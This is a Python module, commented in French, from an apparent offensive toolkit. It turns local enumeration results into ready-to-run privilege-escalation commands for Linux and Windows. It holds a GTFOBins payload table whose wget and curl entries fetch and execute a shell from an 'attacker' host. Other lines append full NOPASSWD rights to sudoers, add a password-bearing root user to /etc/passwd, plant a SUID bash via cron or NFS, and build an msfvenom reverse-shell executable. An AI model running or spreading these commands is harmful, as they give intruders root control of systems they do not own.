"""
Module  : privesc.py
Description : Élévation de privilèges guidée — Linux (SUID, sudo, cron, kernel,
              capabilities, NFS, writeable paths) et Windows (services, registry,
              tokens, UAC).
              Utilise les résultats de local_enum pour proposer des vecteurs concrets.
"""

import re
from typing import Dict, List, Any, Optional

try:
    from tool_style import ToolStyle
except ImportError:
    class ToolStyle:
        def notify_info(self, m):    print(f"[*] {m}")
        def notify_success(self, m): print(f"[+] {m}")
        def notify_warning(self, m): print(f"[!] {m}")
        def notify_error(self, m):   print(f"[-] {m}")
        def notify_found(self, m):   print(f"[>>] {m}")

from shell_session import ShellSession

# GTFOBins : binaire → commande privesc SUID
_GTFOBINS: Dict[str, str] = {
    "nmap":    "nmap --interactive\n!sh",
    "vim":     "vim -c ':!/bin/sh'",
    "vi":      "vi -c ':!/bin/sh'",
    "find":    "find . -exec /bin/sh -p \\;",
    "bash":    "bash -p",
    "sh":      "sh -p",
    "python":  "python -c 'import os; os.execl(\"/bin/sh\",\"sh\",\"-p\")'",
    "python3": "python3 -c 'import os; os.execl(\"/bin/sh\",\"sh\",\"-p\")'",
    "perl":    "perl -e 'exec \"/bin/sh\";'",
    "ruby":    "ruby -e 'exec \"/bin/sh\"'",
    "php":     "php -r 'pcntl_exec(\"/bin/sh\");'",
    "env":     "env /bin/sh -p",
    "cp":      "cp /bin/bash /tmp/bash; chmod +s /tmp/bash; /tmp/bash -p",
    "awk":     "awk 'BEGIN {system(\"/bin/sh\")}'",
    "less":    "less /etc/passwd\n!/bin/sh",
    "more":    "more /etc/passwd\n!/bin/sh",
    "man":     "man man\n!/bin/sh",
    "ftp":     "ftp\n!/bin/sh",
    "gdb":     "gdb -ex '!sh'",
    "strace":  "strace -o /dev/null /bin/sh",
    "tee":     "echo 'ALL ALL=(ALL) NOPASSWD: ALL' | tee -a /etc/sudoers",
    "wget":    "wget http://attacker/shell -O /tmp/shell && chmod +x /tmp/shell && /tmp/shell",
    "curl":    "curl http://attacker/shell -o /tmp/shell && chmod +x /tmp/shell && /tmp/shell",
    "tar":     "tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh",
    "zip":     "zip /tmp/z.zip /tmp/z.zip -T --unzip-command='sh -c /bin/sh'",
}

# Kernel exploits connus par version
_KERNEL_EXPLOITS = [
    {"kernel": "2.6.",  "name": "Dirty COW",   "cve": "CVE-2016-5195",
     "url": "https://github.com/firefart/dirtycow"},
    {"kernel": "3.13.", "name": "overlayfs",   "cve": "CVE-2015-1328",
     "url": "https://www.exploit-db.com/exploits/37292"},
    {"kernel": "4.4.",  "name": "DirtyPipe",   "cve": "CVE-2022-0847",
     "url": "https://github.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits"},
    {"kernel": "5.8.",  "name": "DirtyPipe",   "cve": "CVE-2022-0847",
     "url": "https://github.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits"},
    {"kernel": "5.13.", "name": "DirtyPipe",   "cve": "CVE-2022-0847",
     "url": "https://github.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits"},
]


class PrivescEngine:

    def __init__(self, session: ShellSession):
        self.session = session
        self.style   = ToolStyle()

    # ── Point d'entrée ──────────────────────────────────────────────────────
    def analyze(self, enum_results: Dict) -> List[Dict]:
        """
        Prend les résultats de LocalEnumerator.enumerate() et retourne une
        liste de vecteurs privesc avec les commandes exactes à exécuter.
        """
        platform = enum_results.get("os", {}).get("platform", "linux")
        vectors  = []

        if platform == "linux":
            vectors += self._check_sudo(enum_results)
            vectors += self._check_suid(enum_results)
            vectors += self._check_capabilities(enum_results)
            vectors += self._check_cron(enum_results)
            vectors += self._check_kernel(enum_results)
            vectors += self._check_nfs(enum_results)
            vectors += self._check_passwd_writable()
            vectors += self._check_env_path()
        else:
            vectors += self._check_windows_services(enum_results)
            vectors += self._check_windows_tokens()
            vectors += self._check_windows_registry(enum_results)
            vectors += self._check_windows_tasks(enum_results)

        order = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3}
        vectors.sort(key=lambda x: order.get(x.get("severity", "LOW"), 9))

        self.style.notify_success(f"Analyse privesc : {len(vectors)} vecteur(s) trouvé(s).")
        return vectors

    # ── Linux : SUDO ─────────────────────────────────────────────────────────
    def _check_sudo(self, enum: Dict) -> List[Dict]:
        sudo_out = enum.get("sudo", "")
        vectors  = []
        matches  = re.findall(r"NOPASSWD:\s*(\S+)", sudo_out)
        for binary in matches:
            bin_name = binary.split("/")[-1]
            payload  = _GTFOBINS.get(bin_name)
            if payload:
                command = f"sudo {payload}"
                detail  = f"sudo -l révèle NOPASSWD sur {binary}"
            else:
                command = f"sudo {binary}  # pas de payload GTFOBins connu — voir gtfobins.github.io/#{bin_name}"
                detail  = f"sudo -l révèle NOPASSWD sur {binary} (binaire non répertorié dans GTFOBins local)"
            vectors.append({
                "type":     "SUDO_NOPASSWD",
                "severity": "CRITICAL",
                "target":   binary,
                "command":  command,
                "detail":   detail,
            })
        # sudo ALL
        if "ALL" in sudo_out and "NOPASSWD" in sudo_out and "(ALL)" in sudo_out:
            vectors.append({
                "type":     "SUDO_ALL",
                "severity": "CRITICAL",
                "target":   "ALL",
                "command":  "sudo /bin/bash",
                "detail":   "Accès sudo (ALL) NOPASSWD — root immédiat",
            })
        return vectors

    # ── Linux : SUID ─────────────────────────────────────────────────────────
    def _check_suid(self, enum: Dict) -> List[Dict]:
        vectors = []
        for path in enum.get("suid_files", []):
            bin_name = path.split("/")[-1].lower()
            if bin_name in _GTFOBINS:
                vectors.append({
                    "type":     "SUID_GTFOBIN",
                    "severity": "HIGH",
                    "target":   path,
                    "command":  _GTFOBINS[bin_name],
                    "detail":   f"Binaire SUID exploitable : {path}",
                })
        return vectors

    # ── Linux : Capabilities ─────────────────────────────────────────────────
    def _check_capabilities(self, enum: Dict) -> List[Dict]:
        vectors = []
        cap_commands = {
            "cap_setuid":            "python3 -c 'import os; os.setuid(0); os.system(\"/bin/bash\")'",
            "cap_dac_read_search":   "cat /etc/shadow",
            "cap_net_raw":           "tcpdump -i eth0 — capture réseau possible",
            "cap_sys_admin":         "mount — accès filesystem possible",
        }
        for line in enum.get("capabilities", []):
            for cap, cmd in cap_commands.items():
                if cap in line.lower():
                    binary = line.split(" ")[0]
                    vectors.append({
                        "type":     "CAPABILITY",
                        "severity": "HIGH",
                        "target":   line,
                        "command":  f"{binary} — {cmd}",
                        "detail":   f"Capability {cap} sur {binary}",
                    })
        return vectors

    # ── Linux : Cron ─────────────────────────────────────────────────────────
    def _check_cron(self, enum: Dict) -> List[Dict]:
        vectors = []
        cron = enum.get("cron", "")
        # Chercher des scripts cron modifiables
        script_paths = re.findall(r"(/[^\s]+\.sh|/[^\s]+/[^\s]+\.py)", cron)
        for script in script_paths:
            out, _ = self.session.exec(f"ls -la {script} 2>/dev/null | grep -v '^total'")
            if "w" in out[4:10]:  # bits d'écriture
                vectors.append({
                    "type":     "CRON_WRITEABLE",
                    "severity": "HIGH",
                    "target":   script,
                    "command":  f"echo 'chmod +s /bin/bash' >> {script}",
                    "detail":   f"Script cron modifiable : {script}",
                })
        # Wildcard injection dans tar/zip dans les crons
        if "tar" in cron and "*" in cron:
            vectors.append({
                "type":     "CRON_WILDCARD",
                "severity": "HIGH",
                "target":   "cron tar wildcard",
                "command":  "echo '' > '--checkpoint=1'; echo '' > '--checkpoint-action=exec=sh shell.sh'",
                "detail":   "Wildcard injection possible dans une commande tar cronjob",
            })
        return vectors

    # ── Linux : Kernel ───────────────────────────────────────────────────────
    def _check_kernel(self, enum: Dict) -> List[Dict]:
        kernel = enum.get("os", {}).get("kernel", "")
        vectors = []
        for entry in _KERNEL_EXPLOITS:
            if kernel.startswith(entry["kernel"]):
                vectors.append({
                    "type":     "KERNEL_EXPLOIT",
                    "severity": "CRITICAL",
                    "target":   kernel,
                    "command":  f"wget {entry['url']} && compile && ./exploit",
                    "detail":   f"{entry['name']} ({entry['cve']}) — kernel {kernel}",
                })
        return vectors

    # ── Linux : NFS ──────────────────────────────────────────────────────────
    def _check_nfs(self, enum: Dict) -> List[Dict]:
        nfs = enum.get("nfs_exports", "")
        vectors = []
        if "no_root_squash" in nfs.lower():
            # Extraire le chemin exporté
            paths = re.findall(r"^(/[^\s(]+)", nfs, re.MULTILINE)
            for path in paths:
                vectors.append({
                    "type":     "NFS_NO_ROOT_SQUASH",
                    "severity": "CRITICAL",
                    "target":   path,
                    "command": (
                        f"# Sur l'attaquant (root) :\n"
                        f"mount -t nfs {self.session.target}:{path} /mnt/nfs\n"
                        f"cp /bin/bash /mnt/nfs/bash\n"
                        f"chmod +s /mnt/nfs/bash\n"
                        f"# Sur la cible :\n"
                        f"{path}/bash -p"
                    ),
                    "detail":   f"NFS export {path} avec no_root_squash",
                })
        return vectors

    # ── Linux : /etc/passwd writable ────────────────────────────────────────
    def _check_passwd_writable(self) -> List[Dict]:
        out, _ = self.session.exec("ls -la /etc/passwd 2>/dev/null | awk '{print $1}'")
        if out and ("w" in out[4:7] or "w" in out[7:10]):
            return [{
                "type":     "PASSWD_WRITABLE",
                "severity": "CRITICAL",
                "target":   "/etc/passwd",
                "command": (
                    "python3 -c \"import crypt;"
                    "print('root2:' + crypt.crypt('hacked','\\$6\\$salt') + ':0:0:root:/root:/bin/bash')\" "
                    ">> /etc/passwd && su root2"
                ),
                "detail":   "/etc/passwd est modifiable — ajout d'un utilisateur root",
            }]
        return []

    # ── Linux : PATH injection ───────────────────────────────────────────────
    def _check_env_path(self) -> List[Dict]:
        out, _ = self.session.exec("echo $PATH")
        vectors = []
        # Vérifier si un chemin vide ou . est dans le PATH
        if "::" in out or out.startswith(":") or ":." in out:
            vectors.append({
                "type":     "PATH_INJECTION",
                "severity": "HIGH",
                "target":   out,
                "command":  "mkdir -p /tmp/evil; echo -e '#!/bin/bash\\nbash -i' > /tmp/evil/ls; chmod +x /tmp/evil/ls; export PATH=/tmp/evil:$PATH",
                "detail":   "PATH contient un chemin vide ou relatif — hijacking possible",
            })
        return vectors

    # ── Windows : Services unquotés ──────────────────────────────────────────
    def _check_windows_services(self, enum: Dict) -> List[Dict]:
        unquoted = enum.get("unquoted_services", "")
        vectors  = []
        for line in unquoted.splitlines():
            if line.strip():
                vectors.append({
                    "type":     "WIN_UNQUOTED_SERVICE",
                    "severity": "HIGH",
                    "target":   line.strip(),
                    "command":  "msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ip> LPORT=4444 -f exe -o <path>.exe",
                    "detail":   f"Service avec chemin non-quoté : {line.strip()}",
                })
        return vectors

    # ── Windows : Token Impersonation ────────────────────────────────────────
    def _check_windows_tokens(self) -> List[Dict]:
        out, _ = self.session.exec("whoami /priv 2>nul | findstr /i seimpersonate")
        if "seimpersonate" in out.lower():
            return [{
                "type":     "WIN_TOKEN_IMPERSONATION",
                "severity": "CRITICAL",
                "target":   "SeImpersonatePrivilege",
                "command":  "PrintSpoofer.exe -i -c cmd  # ou JuicyPotatoNG.exe",
                "detail":   "SeImpersonatePrivilege activé — PrintSpoofer/JuicyPotato applicable",
            }]
        return []

    # ── Windows : Registry ───────────────────────────────────────────────────
    def _check_windows_registry(self, enum: Dict) -> List[Dict]:
        reg = enum.get("registry_run", "")
        vectors = []
        for line in reg.splitlines():
            if line.strip() and "REG_SZ" in line:
                parts = line.split()
                if len(parts) >= 3:
                    path = " ".join(parts[2:])
                    out, _ = self.session.exec(
                        f'icacls "{path}" 2>nul | findstr "(W)"'
                    )
                    if out:
                        vectors.append({
                            "type":     "WIN_REGISTRY_RUN",
                            "severity": "HIGH",
                            "target":   path,
                            "command":  f'copy malicious.exe "{path}"',
                            "detail":   f"Clé Run registry vers exécutable modifiable : {path}",
                        })
        return vectors

    # ── Windows : Scheduled Tasks ─────────────────────────────────────────────
    def _check_windows_tasks(self, enum: Dict) -> List[Dict]:
        tasks = enum.get("scheduled_tasks", "")
        vectors = []
        for line in tasks.splitlines():
            if line.strip() and ".exe" in line.lower():
                exe = re.search(r"([A-Z]:\\[^\s]+\.exe)", line, re.I)
                if exe:
                    path = exe.group(1)
                    out, _ = self.session.exec(f'icacls "{path}" 2>nul | findstr "(W)"')
                    if out:
                        vectors.append({
                            "type":     "WIN_TASK_WRITABLE",
                            "severity": "HIGH",
                            "target":   path,
                            "command":  f'copy malicious.exe "{path}"',
                            "detail":   f"Exécutable de tâche planifiée modifiable : {path}",
                        })
        return vectors

    # ── Affichage ────────────────────────────────────────────────────────────
    def display(self, vectors: List[Dict]):
        if not vectors:
            self.style.notify_info("Aucun vecteur privesc identifié.")
            return
        print(f"\n{'='*60}")
        print(f"  VECTEURS PRIVESC ({len(vectors)})")
        print(f"{'='*60}")
        for i, v in enumerate(vectors, 1):
            sev_tag = {"CRITICAL": "CRIT", "HIGH": "HIGH", "MEDIUM": "MED", "LOW": "LOW"}.get(
                v["severity"], "?"
            )
            print(f"\n  {i:02d}. [{sev_tag}] {v['type']}  —  {v['target']}")
            print(f"       {v['detail']}")
            print(f"       CMD : {v['command'][:100]}")
        print()
